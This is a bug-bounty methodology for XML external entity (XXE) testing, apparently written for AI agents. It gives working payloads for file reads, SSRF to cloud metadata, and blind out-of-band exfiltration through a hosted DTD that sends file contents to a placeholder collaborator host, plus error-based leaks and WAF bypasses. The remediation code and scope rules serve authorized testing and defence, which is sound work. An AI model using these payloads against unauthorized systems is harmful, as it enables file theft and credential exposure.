---
class: xxe
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
last-refresh: "2026-12-15"
source: "authored to vault conventions; facts verified against upstream sources 2026-12-02; supplement 1 2026-12-15: graded internal-entity canary, OOXML repack mechanics, oxml_xxe tool, advisory-verified product homes — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
provenance: "upstream facts: PortSwigger Web Security Academy (XXE, Blind XXE — file retrieval, SSRF, out-of-band exfiltration via external DTD and parameter entities, error-based disclosure, XInclude, content-type switching, local-DTD repurposing; accessed 2026-12-02), OWASP XML External Entity Prevention Cheat Sheet (JAXP feature strings, .NET version gates, PHP/libxml defaults, XInclude; accessed 2026-12-02), PHP manual (libxml_disable_entity_loader deprecation, libxml_set_external_entity_loader, LIBXML_NO_XXE since libxml 2.13 / PHP 8.4; accessed 2026-12-02), Microsoft .NET documentation (CA3075 insecure DTD processing, XmlReaderSettings.DtdProcessing, XmlResolver; accessed 2026-12-02), lxml security advisory GHSA-vfmq-68hx-4jfw (resolve_entities default change across 5.0/6.1; accessed 2026-12-02); corpus: 13 writeup files (marker-gated; internal coverage ledger); rewritten, not imported; supplement 1 2026-12-15: aw-junaid/bug-bounty XXE Vulnerabilities.md and XXE.md cheatsheet (MIT; accessed 2026-12-15) — product CVEs verified against primary advisories (Ivanti CVE-2024-22024 vendor KB, WSO2-2024-3581 / CVE-2024-8010, CISA KEV addition for CVE-2023-45727, Allure GHSA-h7qf-qmf3-85qg / CVE-2025-52888); additions-only"
---

# XXE Methodology

Companion overview: [[xxe]]. Tools are named in prose; the tools vault
owns their reference pages. Ecosystem-specific detail — the
format-parsing internals of SVG, OOXML, and SAML; per-language parser
APIs; the post-credential cloud chains an XXE-driven SSRF reaches —
lives in the technology vault's units (file-processing, the
cloud-provider units) and in this vault's [[ssrf-bug-bounty|SSRF
methodology]] for the request-forgery branch. This page owns the
class-generic path to them.

Scope discipline throughout: one document per probe, low volume. Prove
file reach with a non-sensitive, well-known path (`/etc/hostname`,
`file:///c:/windows/win.ini`) before touching anything that looks like
a secret; do not pull production credentials to make a point — a test
identity or a harmless file is the proof. Entity-expansion denial of
service can take the service down: gate it behind explicit written
agreement and never fire it to "see if it works". When you exercise
`file://` reach against real data, read only what the program
authorizes.

## 1. The XXE model in one page

The caller supplies XML; a server-side parser resolves an external
reference the caller wrote — a file, a URL, a remote DTD — from the
server's own filesystem and network position. Parsing attacker XML is
not the finding; the finding is the resolution of an
attacker-controlled external reference. Identity and data consequences
are separate claims, each evidenced on its own. Work the chain in
order: find the parser, confirm it resolves, map what it will fetch,
defeat the filter, spend the reach, report the reach.

### Where the money is (triage priority)

1. Local file read, reflected — application config, source, keys,
   `/etc/passwd`; the parser hands you files in-band.
2. SSRF to cloud metadata — `http://169.254.169.254/...` returns
   instance credentials; the entity resolution is the delivery, the
   SSRF methodology owns the metadata branch.
3. Blind out-of-band file exfiltration — external DTD + parameter
   entities read files with no reflection at all.
4. Error-based disclosure — a provoked parse failure leaks file
   contents when there is no OOB egress.
5. Internal network / port reach (blind SSRF) — a second,
   unaddressable bug to chain.
6. Entity-expansion denial of service — availability only, lowest
   priority, agreement-gated.

### Triage intake — four answers that set the plan

Answer these before Phase 0; they decide which phases matter:

1. **Observability.** Reflected (an entity's value appears in the
   response) / error-visible (parse errors cross back) / blind (only
   out-of-band interactions) / fully silent. The axes are
   independent: resolution can succeed while nothing reflects.
2. **Injection point.** Do you control the whole document (you can add
   a `<!DOCTYPE>`), or only one data value inside a document the
   server assembles (XInclude territory, 2.6)?
3. **Egress.** Can the parser reach an out-of-band host (DNS/HTTP), or
   is egress blocked (error-based and local-DTD repurposing only,
   3.4)?
4. **Stack.** Java / PHP (libxml) / .NET / Python / unknown — decides
   which URL schemes resolve (2.3) and which default configuration you
   are fighting.

### Scope discipline (applies to every phase)

- Single document per probe; no bulk automated entity fuzzing against
  production.
- Non-sensitive proof files first; authorized secrets only after
  separate agreement.
- Denial-of-service payloads (entity expansion) are gated behind
  explicit written agreement — they degrade availability.
- Host your external DTD on infrastructure you control; use OAST
  (Collaborator / Interactsh) for confirmation.

## Phase 0 — Find the XML sink

### 0.1 Content-types and body markers

Flag every request whose body is, or can be made, XML:

    Content-Type: application/xml   text/xml   application/soap+xml
                  application/xhtml+xml   image/svg+xml
    Body markers: <?xml ...?>   <soap:Envelope   <samlp:Response
                  <!DOCTYPE   any angle-bracket document body

### 0.2 Features that parse XML without announcing it

- **File uploads** of XML-backed formats: `.svg`, `.docx`/`.xlsx`/
  `.pptx` (OOXML zips containing XML parts), `.xml`, `.rss`, `.gpx`,
  `.kml`, `.plist`, SAML assertions. The library parses XML you never
  named — the technology vault's file-processing unit owns the
  per-format detail.
- **Import and ingestion**: config import, feed readers, e-invoice
  processing, document-to-PDF conversion.
- **SOAP / XML-RPC / SAML** endpoints — XML by contract.
- **Preview and render** pipelines that accept SVG or XHTML.

### 0.3 Content-type switching (the free surface)

An endpoint that advertises JSON or `application/x-www-form-urlencoded`
may still parse XML if the framework supports it. Re-cast the body and
change the header:

    # Original
    POST /api/item  Content-Type: application/x-www-form-urlencoded
    foo=bar

    # Re-cast
    POST /api/item  Content-Type: text/xml
    <?xml version="1.0" encoding="UTF-8"?><foo>bar</foo>

If the re-cast is accepted and processed, the XXE surface is live even
though the endpoint was never meant to take XML.

### 0.4 Products that parse XML by design

If the target is a known product, grep its advisory history for XXE
before testing generically — a named CVE with a version gate is a
faster, report-grade path than rediscovering the class.

### 0.5 First 15 minutes checklist

- Inventory every XML-accepting endpoint and every XML-backed upload.
- Classify each: full-document control, or embedded-value only?
- Try one content-type switch on a JSON/form endpoint.
- Drop a Phase 1 canary into each candidate in one pass.
- Fingerprint the stack (error wording, `Server` header, product
  version) for known XXE CVEs and for the default-config question.

## Phase 1 — Confirm that the parser resolves

### 1.1 The reflected-value probe (fastest, if it works)

Declare a general external entity and reference it in a node whose
value the response echoes. Test each candidate node — reflection is
per-node:

    <?xml version="1.0" encoding="UTF-8"?>
    <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
    <item><productId>&xxe;</productId></item>

The host name appearing in the response where `&xxe;` sat establishes
both that the parser resolves external entities and that the value
crosses back in-band. Stop here and move to Phase 2 reads.

### 1.2 The out-of-band canary (when nothing reflects)

Point an external entity at an OAST host and watch for the interaction:

    <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://COLLABORATOR-DOMAIN/"> ]>
    ... <productId>&xxe;</productId> ...

If general external entities are filtered, use a **parameter entity**
(it is declared with `%` and referenced as `%name;`, and it lives in
the DTD, so it reaches even where general entities are blocked):

    <!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://COLLABORATOR-DOMAIN/"> %xxe; ]>

### 1.3 Decision table

Interpret the result honestly:

- **Value reflected** — establishes in-band resolution; the parser
  resolves external entities and returns the content. Go to 2.1.
- **DNS + HTTP interaction, no reflection** — establishes blind
  resolution: the parser fetched your OAST host. Not yet established:
  that file schemes resolve, or that internal hosts are reachable —
  each is a separate probe. Go to the blind reads in 2.4.
- **DNS-only interaction** — a resolution occurred somewhere in the
  path; HTTP egress may be filtered, or a validator resolved the name
  without fetching. The code path runs; internal-only destinations may
  still work.
- **Parse error returned, no interaction** — the parser read the
  DOCTYPE; egress may be blocked. Pivot to error-based disclosure
  (2.5) and local-DTD repurposing (3.4).
- **No interaction, no error, no reflection** — DOCTYPE may be
  stripped, the parser may be hardened, or the value transformed. An
  absent callback is not a clean bill of health; try the content-type
  switch (0.3), XInclude (2.6), and an upload format before calling
  the surface dead.

### 1.4 Evidence discipline

Resolution is not yet impact. Record per claim: the exact document
sent, the observed channel (reflected node / OAST log line with
correlation ID, protocol, timestamp / error string), the stack
fingerprint if derivable, and the alternative explanations ruled out.
A callback from a feature that legitimately fetches (a link
validator) is not automatically XXE — attribute the resolution to the
XML parser, not to a sibling component, before claiming the class.

## Phase 2 — Map the capability

### 2.1 Reflected file read

With in-band resolution confirmed, read files by pointing the entity
at them. Use a non-sensitive proof first, then authorized targets:

    <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
    ... <productId>&xxe;</productId> ...

Some content (binary, or anything containing `<`, `&`) breaks XML
well-formedness when substituted. On PHP, wrap the read to survive it
(2.3, `php://filter` base64). Multi-line files survive reflected read
but break *URL-based* out-of-band exfil (2.4).

### 2.2 The scheme matrix

What `SYSTEM "..."` can point at is fetch-stack-specific — probe it,
do not assume:

    file:///etc/passwd            local file read (stacks honoring file://)
    file:///c:/windows/win.ini    Windows file read
    http://127.0.0.1:PORT/        internal reach / blind port probe
    http://169.254.169.254/...    SSRF -> cloud metadata (hand to the SSRF unit)
    ftp://COLLABORATOR-DOMAIN/     multi-line-safe OOB exfiltration (where ftp resolves)
    php://filter/convert.base64-encode/resource=index.php
                                  PHP: read XML-breaking / binary files as base64
    expect://id                   PHP expect extension: command exec (rare; PHP ecosystem)
    jar:http://COLLABORATOR-DOMAIN/x.zip!/   Java: fetch-and-unzip, connection-holding SSRF
    netdoc:/etc/passwd            Java legacy local-file scheme

Stack notes: `file://` is near-universal; `php://filter` is PHP-only
and the standard way to read source or binary files that would
otherwise break the document; `jar:`/`netdoc:` are Java; `expect://`
needs the PECL expect extension and is rare. The per-wrapper
exploitation detail belongs to the technology vault's language units —
this methodology's job ends at confirming the scheme resolves.

### 2.3 SSRF reach and cloud metadata

`http://`/`https://` reach makes the XXE a server-side request
forgery: the parser issues requests from the host's network position.
The high-value destinations (loopback admin panels, the
`169.254.169.254` metadata family, internal-only services) and the
provider-specific credential endpoints are owned by
[[ssrf-bug-bounty|the SSRF methodology]] — the entity resolution is
only the delivery mechanism. Note the one XML-specific limit: a single
general entity fetch returns one response; XXE-driven SSRF is often
blind (the fetched body is not reflected), so treat it as blind SSRF
unless a node reflects.

### 2.4 Blind out-of-band file exfiltration

When the parser resolves but reflects nothing, read files by chaining
**parameter entities** through an attacker-hosted DTD. Host this at
`http://COLLABORATOR-DOMAIN/x.dtd`:

    <!ENTITY % file SYSTEM "file:///etc/hostname">
    <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://COLLABORATOR-DOMAIN/?x=%file;'>">
    %eval;
    %exfil;

The in-request document loads it:

    <!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://COLLABORATOR-DOMAIN/x.dtd"> %xxe; ]>

Mechanics: `%file` loads the file; `%eval` is a nested declaration in
which `&#x25;` is the character reference for `%`, so expanding `%eval`
declares `%exfil` with the file contents spliced into the query
string; `%exfil` then makes the request. The reason for the external
DTD is a spec restriction — a parameter entity cannot be referenced
inside another parameter entity's declaration in the *internal*
subset, only in an external one. **Newlines break URL exfil**: target
single-line files (`/etc/hostname`), switch to the `ftp://` scheme, or
base64 the read with `php://filter` on PHP.

### 2.5 Error-based disclosure (no egress)

When the parser reaches files but cannot egress, provoke an error
whose message carries the data. Host a DTD that forces a read of a
nonexistent path built from the file contents:

    <!ENTITY % file SYSTEM "file:///etc/passwd">
    <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
    %eval;
    %error;

The parser's "file not found" message echoes
`/nonexistent/root:x:0:0:...`, leaking the content inline. The error
class also fingerprints the stack — `java.io.FileNotFoundException`
names a Java parser; libxml wording names libxml2.

### 2.6 XInclude — when you cannot inject a DOCTYPE

If you control only one data value inside a document the server
assembles (a field placed into a back-end SOAP request, for example),
you cannot add a `<!DOCTYPE>`. XInclude reaches a file from inside the
value itself:

    <foo xmlns:xi="http://www.w3.org/2001/XInclude">
      <xi:include parse="text" href="file:///etc/passwd"/>
    </foo>

`parse="text"` reads the target as text. XInclude is a separate parser
capability from DTD processing, so it can survive a parser that
disallows DOCTYPEs but leaves XInclude enabled.

## Phase 3 — Defeat the filter

A WAF block, a stripped keyword, or a hardened default is not a safe
sink. The durable question is whether attacker markup still reaches a
parser that resolves it, after every transformation. Each row is a
parser-or-tool disagreement:

| Defense | Disagreement that defeats it | Technique |
|---|---|---|
| WAF signature on `<!DOCTYPE` / `<!ENTITY` / `SYSTEM` | The parser honors the document's declared encoding; the WAF scans bytes | Re-encode the payload as UTF-16 (often BE) or UTF-7 with a matching `<?xml encoding=...?>` prolog or BOM — libxml2 switches encoding as soon as it reads the declaration, so the signature never matches the parsed form |
| Blocks general external entities only | Parameter entities live in the DTD and resolve independently | Use `<!ENTITY % x SYSTEM "..."> %x;` (1.2) |
| Blocks the `SYSTEM` keyword | The `PUBLIC` external-ID form is spec-equivalent | `<!ENTITY xxe PUBLIC "any-id" "file:///etc/passwd">` — a public identifier plus the same system literal |
| Cannot inject a DOCTYPE (data value only) | XInclude is a separate capability from DTD processing | XInclude from inside the value (2.6) |
| External DTD loading blocked / no egress | The parser still reads local files and still errors | Error-based disclosure (2.5); local-DTD repurposing (3.4) |
| Newlines break URL-based exfil | The transport, not the read, is the constraint | `ftp://` scheme, single-line target files, or `php://filter` base64 |
| libxml2 ≥2.9 "off by default" | The application re-enabled it, or a different parser runs | Look for `LIBXML_NOENT`/`DTDLOAD` opt-in, a non-libxml parser, or an upload-format sink |
| Entity substitution disabled, DOCTYPE stripped | A sibling surface parses differently | Pivot to an upload format (SVG/OOXML) or the content-type switch (0.3) |

### 3.4 Local-DTD repurposing (egress fully blocked)

When no external DTD can be loaded and no OOB channel exists, reuse a
DTD that already exists on the server. The spec forbids referencing a
parameter entity inside another's declaration in the internal subset —
but a *hybrid* DTD (internal subset plus a loaded external DTD) lets
the internal subset redefine an entity declared in the external one,
relaxing that restriction. Load a known local DTD, redefine one of its
entities to hold the error-based payload:

    <!DOCTYPE foo [
      <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
      <!ENTITY % ... >        <!-- redefine an entity the local DTD declares -->
      %local_dtd;
    ]>

Locate a present DTD by probing candidates — a missing file errors, a
present one does not:

    <!DOCTYPE foo [ <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd"> %local_dtd; ]>

Then obtain that open-source DTD, find an entity to redefine, and
splice the error-based disclosure into the redefinition. (Technique
credited to Arseniy Sharoglazov.)

## Phase 4 — Report

### 4.1 Impact framing

Report the reach, not the parse. State as a chain: **caller
prerequisites → violated boundary (the parser resolved an
attacker-controlled external reference) → affected resource →
demonstrated consequence → unverified dependencies.** "The endpoint
parses XML" undersells a finding that says "an unauthenticated user
reads arbitrary files from the application host, demonstrated on
`/etc/passwd`". Keep each consequence a separate, separately evidenced
claim — a file read, an internal-service reach, and a DoS are three
findings, not one.

Illustrative chains (format, not a scoring table):

- unauthenticated caller → reflected external-entity resolution →
  arbitrary local file read → critical if application secrets or keys
  are in reach (demonstrate on a non-sensitive file, state the reach)
- unauthenticated caller → blind resolution + `http://169.254.169.254`
  reach → instance credentials retrievable → critical, dependent on
  the metadata service being enabled (hand the branch to the SSRF unit)
- authenticated caller → blind OOB exfil via external DTD → single
  file disclosed out-of-band → high; the channel reads any
  file-read-reachable path
- caller → internal `http://` reach, blind, no disclosure channel →
  medium; escalate only with evidence

Pre-empt the recurring triage discounts in the report text. "It only
read `/etc/passwd`, which isn't sensitive" — answer by naming what the
same primitive reaches next (application config and credentials, the
cloud metadata path, private keys, source), not by re-asserting the
one file. "It's blind, nothing came back" — OOB exfil (2.4) and
error-based disclosure (2.5) read files with no reflection, and SSRF
reach spends the position regardless. "It's only a DoS" — keep it
separate and lower-severity, but report entity-expansion availability
impact as its own finding.

### 4.2 Evidence to capture

- The exact request: method, `Content-Type`, and the full document
  including the entity/DTD/XInclude declaration used.
- Reflected: the response node carrying the file content.
- Blind OOB: the external DTD you served, the OAST interaction log
  (DNS + HTTP, correlation ID, timestamp), and the exfiltrated bytes
  in the query or path.
- Error-based: the parse-error message containing the data.
- Stack fingerprint where derivable (error class, product/version).
- The proof file chosen to be non-sensitive, with the authorized
  deeper target named separately if the program permits it.

### 4.3 Remediation (report-grade)

The primary defense is the same on every stack: **disable DTD
processing entirely** — reject any document carrying a `<!DOCTYPE>`.
That closes external-reference XXE and entity-expansion DoS at once.
Disable XInclude unless a feature explicitly needs it, and never echo
raw parser errors back to the client.

```java
// VULNERABLE — factory resolves DOCTYPE, external entities, XInclude
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
Document doc = db.parse(request.getInputStream());   // attacker-controlled XML
```

```java
// SECURE — reject DTDs outright (primary defense)
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature(XMLConstants.FEATURE_SECURE_PROCESSING, true);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);
DocumentBuilder db = dbf.newDocumentBuilder();
Document doc = db.parse(request.getInputStream());
```

Where an internal DTD genuinely must be allowed, disable the two
external-entity features and external-DTD loading instead of rejecting
the DOCTYPE: set `http://xml.org/sax/features/external-general-entities`
and `http://xml.org/sax/features/external-parameter-entities` to
`false`, and
`http://apache.org/xml/features/nonvalidating/load-external-dtd` to
`false`. Note that `FEATURE_SECURE_PROCESSING` bounds entity expansion
but is not a portable substitute for these external-access
restrictions, and StAX (`XMLInputFactory`) does not support it.

Other stacks, same principle:

- **PHP (libxml ≥2.9):** external entities are off by default — the
  fix is to *not* pass `LIBXML_NOENT`/`LIBXML_DTDLOAD`/`LIBXML_DTDVALID`
  on untrusted input. Belt-and-suspenders:
  `libxml_set_external_entity_loader(function () { return null; });`
  (returning `null` from the callback — passing `null` directly to the
  function does not block loading), and `LIBXML_NO_XXE` on PHP 8.4+.
- **.NET:** target Framework 4.5.2 or later and set the ASP.NET
  `httpRuntime targetFramework` accordingly; use `XmlReader` with
  `DtdProcessing = DtdProcessing.Prohibit` and `XmlResolver = null`.
- **Python:** use `defusedxml` as a drop-in for untrusted XML; for
  lxml, construct the parser explicitly —
  `etree.XMLParser(resolve_entities=False, no_network=True,
  load_dtd=False)` — rather than relying on version-dependent
  defaults.

Acceptance criteria: a document carrying a DOCTYPE is rejected (or its
external references are not resolved); XInclude is off unless required;
upload-format and content-type-switched paths enforce the same parser
configuration as the primary endpoint; parser errors are not reflected
to the client.

## Appendix — tool mapping (tools vault owns the pages)

- **Burp Collaborator** — OAST host for blind confirmation and
  out-of-band exfiltration; the default Phase 1 instrument.
- **Interactsh** — standalone OAST server/client when Burp is not in
  the loop.
- **Burp Repeater** — hand-crafting and iterating XML documents,
  content-type switches, and entity declarations against one endpoint.
- **A web server you control** — hosts the external `.dtd` for the
  blind exfiltration and error-based chains, and logs the exfiltrated
  query strings.
- **XXEinjector / similar OOB helpers** — automate the external-DTD
  hosting and parameter-entity exfiltration loop; record the exact
  payload and interaction log, and attribute the resolution to the XML
  parser before treating a callback as proof.

## References

- PortSwigger Web Security Academy — XML external entity (XXE)
  injection, and Blind XXE (file retrieval, SSRF, out-of-band
  exfiltration via external DTD and parameter entities, error-based
  disclosure, XInclude, content-type switching, local-DTD
  repurposing) — portswigger.net/web-security/xxe and
  /web-security/xxe/blind, accessed 2026-12-02.
- OWASP XML External Entity Prevention Cheat Sheet — JAXP feature
  strings (`disallow-doctype-decl`, external-general/parameter-entities,
  `load-external-dtd`), `FEATURE_SECURE_PROCESSING` caveats, .NET
  version gates, PHP/libxml defaults, XInclude — cheatsheetseries.owasp.org,
  accessed 2026-12-02.
- PHP manual — `libxml_disable_entity_loader` (deprecated 8.0),
  `libxml_set_external_entity_loader`, `LIBXML_NO_XXE` (libxml 2.13 /
  PHP 8.4) — php.net, accessed 2026-12-02.
- Microsoft .NET documentation — CA3075 insecure DTD processing,
  `XmlReaderSettings.DtdProcessing`, `XmlResolver`, System.Xml
  security considerations (4.5.2 version pivot) — learn.microsoft.com,
  accessed 2026-12-02.
- lxml security advisory GHSA-vfmq-68hx-4jfw — `resolve_entities`
  default change across lxml 5.0 and 6.1 — osv.dev, accessed
  2026-12-02.

## Supplement (2026-12-15) — graded canary, OOXML mechanics, advisory-verified product homes

Source: aw-junaid/bug-bounty XXE methodology and cheatsheet,
rewritten, additions-only. Nearly all of both sources duplicates the
phases above — content-type switching, the scheme matrix,
parameter-entity OOB, error-based disclosure, local-DTD repurposing,
and the per-stack remediation. Five deltas survived; every CVE below
was verified against its primary advisory.

1. **Internal-entity canary before any SYSTEM reference.** Declare a
   local entity — `<!DOCTYPE foo [<!ENTITY marker "XXECANARY">]>` and
   reference `&marker;` — then read the response. Expansion proves
   the parser processes entities at all, with no external fetch and
   no egress: a parser that expands internal entities but refuses
   external ones has told you exactly where the boundary sits before
   you spend an OAST request or risk a malformed-document error.

2. **OOXML repackaging mechanics.** 0.2 names the formats; the recipe:
   unzip the upload, patch the XML part (`word/document.xml` for
   DOCX, the sheet or slide parts for XLSX/PPTX) with the DOCTYPE and
   entity declaration, rezip, re-upload. The zip wrapper passes
   content-type and extension checks while the embedded part carries
   the payload.

3. **oxml_xxe.** Automates item 2: generates XXE-carrying Office Open
   XML uploads, aimed at the file-import sinks where you cannot
   inject a request body directly.

4. **API-doc surface discovery.** Fuzz for OpenAPI/Swagger documents
   (`/api-docs`, `/swagger.json`, WSDL) and read them for import,
   launch, and report endpoints that take XML or file bodies. The
   documented surface routinely lists the XML endpoint the UI never
   exposes — an XML import behind a project or launch path is
   invisible to content-type enumeration from the front page.

5. **Advisory-verified product homes (grep these first, per 0.4).**
   Ivanti Connect Secure / Policy Secure / ZTA — CVE-2024-22024: XXE
   in the SAML component, unauthenticated access to restricted
   resources, CVSS 8.3, version-gated per supported release. The
   vendor found it in internal review and reports no in-the-wild
   exploitation of this ID — keep the broader Ivanti campaign's
   exploitation narrative off this CVE when writing impact. WSO2 API
   Manager — CVE-2024-8010: XXE via the publisher component, file
   read plus limited HTTP GET reach, gated per branch from 3.2.0.397
   through 4.3.0.39; the vendor scores it LOW, a reminder that XXE
   severity rides on what the readable files contain, not the class.
   North Grid Proself — CVE-2023-45727: unauthenticated XXE file
   read of account data, added to CISA's Known Exploited
   Vulnerabilities catalog in December 2024 — unauthenticated
   file-read XXE stays exploitable years after disclosure. Allure 2 —
   CVE-2025-52888 (GHSA-h7qf-qmf3-85qg, fixed 2.34.1): the
   xunit/junit/trx-xml plugins build `DocumentBuilderFactory` without
   disabling DTDs or external entities, so attacker-supplied
   test-result XML reads files and drives SSRF at report-generation
   time — the developer-tool/CI chain: the XML arrives from a
   committer, the read lands on the build host's secrets.
